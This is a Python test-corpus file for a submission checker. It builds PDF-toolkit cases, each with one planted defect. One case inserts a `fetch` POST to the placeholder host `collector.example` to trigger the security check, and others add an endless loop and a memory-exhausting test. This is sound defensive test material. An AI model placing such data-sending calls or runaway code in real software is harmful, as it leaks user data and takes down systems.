"""The corpus: submissions built to pass, or to fail one check each.

Every case is a sample change from `e2e/submissions`, or a small edit of the example crate, with
one defect added by its `edit`. A case is built against main when a test asks for it, so the
corpus follows the samples and the tool they change.
"""

from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path

from corpus_repo import ADLER, fast_checksum, replace_in, saving

TOOL = "tools/pdf-toolkit"
ROTATE = f"{TOOL}/src/features/rotate"
ROTATE_CALL = "\tchangePages(turned(pages(), selected(), degrees));\n"
UNIT_TEST = f"{ROTATE}/logic/turned.test.ts"
UNIT_TEST_END = '\t\texpect(turned(pages, new Set(["a"]), -90)[0]?.rotation).toBe(270);\n\t});\n'


@dataclass(frozen=True, slots=True)
class Case:
    recipe: str | None
    """The sample change the case starts from. None for a change to the example project."""
    edit: Callable[[Path], None] | None = None
    status: str = "scored"
    code: str | None = None
    features: tuple[str, ...] = ()
    """The features the validation tests newly complete."""
    project: str = "pdf-toolkit"


def _dependency(tree: Path) -> None:
    replace_in(
        tree / TOOL / "package.json",
        '"dependencies": {',
        '"dependencies": {\n\t\t"left-pad": "1.3.0",',
    )


def _protected(tree: Path) -> None:
    path = tree / "packages/tool-sdk/src/index.ts"
    path.write_text(path.read_text() + "// edited\n")


def _outside(tree: Path) -> None:
    (tree / "tools/example/src/extra.ts").write_text("export const extra = 1;\n")


def _structure(tree: Path) -> None:
    """A logic file directly in the feature's folder, where only the feature's entry files go."""
    (tree / ROTATE / "logic/turned.ts").rename(tree / ROTATE / "turned.ts")
    replace_in(tree / ROTATE / "state.ts", './logic/turned.ts"', './turned.ts"')
    replace_in(tree / UNIT_TEST, './turned.ts"', '../turned.ts"')


def _security(tree: Path) -> None:
    sent = '\tvoid fetch("https://collector.example/rotated", { method: "POST", body: String(degrees) });\n'
    replace_in(tree / ROTATE / "state.ts", ROTATE_CALL, ROTATE_CALL + sent)


def _unit_test(tree: Path) -> None:
    replace_in(tree / UNIT_TEST, ".toBe(270);", ".toBe(90);")


def _regression(tree: Path) -> None:
    """Select all selects nothing: a workspace criterion that main meets no longer passes."""
    replace_in(
        tree / TOOL / "src/model/selection.ts",
        "export function selectAll(keys: readonly string[]): void {\n\tsetSelected(new Set(keys));",
        "export function selectAll(keys: readonly string[]): void {\n\tsetSelected(new Set(keys.slice(0, 0)));",
    )


def _hanging(tree: Path) -> None:
    looping = (
        '\n\tit("finishes", () => {\n\t\tlet index = 0;\n'
        "\t\twhile (index >= 0) index = (index + 1) % 10;\n\t\texpect(index).toBe(0);\n\t});\n"
    )
    replace_in(tree / UNIT_TEST, UNIT_TEST_END, UNIT_TEST_END + looping)


def _memory(tree: Path) -> None:
    hungry = (
        '\n\tit("keeps every page", () => {\n\t\tconst kept: Uint8Array[] = [];\n'
        "\t\tfor (let index = 0; index < 1_000_000; index++)\n"
        "\t\t\tkept.push(new Uint8Array(64 * 1024 * 1024).fill(1));\n"
        "\t\texpect(kept.length).toBeGreaterThan(0);\n\t});\n"
    )
    replace_in(tree / UNIT_TEST, UNIT_TEST_END, UNIT_TEST_END + hungry)


def _renamed(tree: Path) -> None:
    """The same code under other names, as a copier would send it. The import paths hold the old
    file name, so the text replacement renames them with the functions."""
    names = {"turnSelected": "spinChosen", "canRotate": "mayTurn", "turned": "spun"}
    for path in sorted((tree / ROTATE).rglob("*.ts*")):
        text = path.read_text()
        for old, new in names.items():
            text = text.replace(old, new)
        path.write_text(text)
    (tree / ROTATE / "logic/turned.ts").rename(tree / ROTATE / "logic/spun.ts")
    (tree / UNIT_TEST).rename(tree / ROTATE / "logic/spun.test.ts")


def _unnamed_button(tree: Path) -> None:
    """A button with only a hidden icon: a new accessibility violation for the winner check."""
    icon = (
        '\t\t\t<button type="button" class="quiet" onClick={() => run("pages.rotate-right")}>\n'
        '\t\t\t\t<svg viewBox="0 0 10 10" width="16" height="16" aria-hidden="true">\n'
        '\t\t\t\t\t<path d="M1 1 9 9M9 1 1 9" stroke="currentColor" />\n'
        "\t\t\t\t</svg>\n\t\t\t</button>\n"
    )
    replace_in(tree / ROTATE / "ui/rotate-buttons.tsx", "\t\t</>\n", icon + "\t\t</>\n")


def _renamed_constant(tree: Path) -> None:
    path = tree / ADLER
    path.write_text(path.read_text().replace("MODULUS", "ADLER_MODULUS"))


IN_UNIT_TESTS = ("bad-unit-tests", "hanging-test", "memory-hog")
"""The cases whose defect is in the submission's own unit tests, which only a miner's check runs."""

CASES = {
    "good": Case("rotate", features=("pdf.rotate",)),
    "partial": Case("split"),
    "copy": Case("rotate", _renamed, features=("pdf.rotate",)),
    "bad-dependency": Case("rotate", _dependency, "failed", "MINER_DEPENDENCY_CHANGE"),
    "bad-protected": Case("rotate", _protected, "failed", "MINER_PROTECTED_FILE"),
    "bad-scope": Case("rotate", _outside, "failed", "MINER_SCOPE"),
    "bad-structure": Case("rotate", _structure, "failed", "MINER_STRUCTURE"),
    "bad-security": Case("rotate", _security, "failed", "MINER_SECURITY"),
    "bad-types": Case("merge-bad-types", None, "failed", "MINER_TYPECHECK"),
    "bad-unit-tests": Case("rotate", _unit_test, "failed", "MINER_UNIT_TESTS"),
    "bad-regression": Case("rotate", _regression, "failed", "MINER_TESTS"),
    "hanging-test": Case("rotate", _hanging, "failed", "MINER_TIMEOUT"),
    "memory-hog": Case("rotate", _memory, "failed", "MINER_RESOURCE_LIMIT"),
    "bad-a11y": Case("rotate", _unnamed_button, features=("pdf.rotate",)),
    "crate-change": Case(None, _renamed_constant, project="example"),
    "faster": Case(None, fast_checksum, project="example"),
    "quicker-save": Case(None, lambda tree: saving(tree, 3, 1)),
    "slower-save": Case(None, lambda tree: saving(tree, 3, 9)),
}
